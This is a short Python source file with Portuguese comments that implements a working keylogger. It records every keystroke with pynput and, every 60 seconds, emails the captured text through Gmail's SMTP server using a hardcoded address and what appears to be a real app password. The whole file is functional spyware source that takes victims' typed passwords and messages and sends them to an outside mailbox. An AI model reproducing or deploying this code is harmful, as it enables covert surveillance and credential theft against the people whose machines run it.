from  pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

#Configuracoes de E-mail
EMAIL_ORIGEM = "keyloggerintest@gmail.com"
EMAIL_DESTINO = "keyloggerintest@gmail.com"
SENHA_EMAIL = "xvbaxthbxnujkvzo"

log = ""

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.tab:  
            log += "\t"
        elif key == keyboard.Key.backspace:
            log += "[BACKSPACE]"
        elif key == keyboard.Key.esc:
            log += "[ESC]"
        else:
            pass # Ignorar outras teclas especiais

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = "Dados capturados pelo Keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            with smtplib.SMTP("smtp.gmail.com", 587, timeout=15) as server:
                server.starttls()
                server.login(EMAIL_ORIGEM, SENHA_EMAIL)
                server.send_message(msg)
            log = ""  # Só limpa após confirmar o envio
            print("E-mail enviado com sucesso.")
        except Exception as e:
            print(f"Erro ao enviar e-mail: {e}")
    
    #Agendar o envio a cada 60 segundos
    timer = Timer(60, enviar_email)
    timer.daemon = True
    timer.start()

#inicia o keylogger e o envio automatico de e-mails
if __name__ == "__main__":
    enviar_email()
    with keyboard.Listener(on_press=on_press) as listener:
        try:
            listener.join()
        except KeyboardInterrupt:
            print("\nEncerrado.")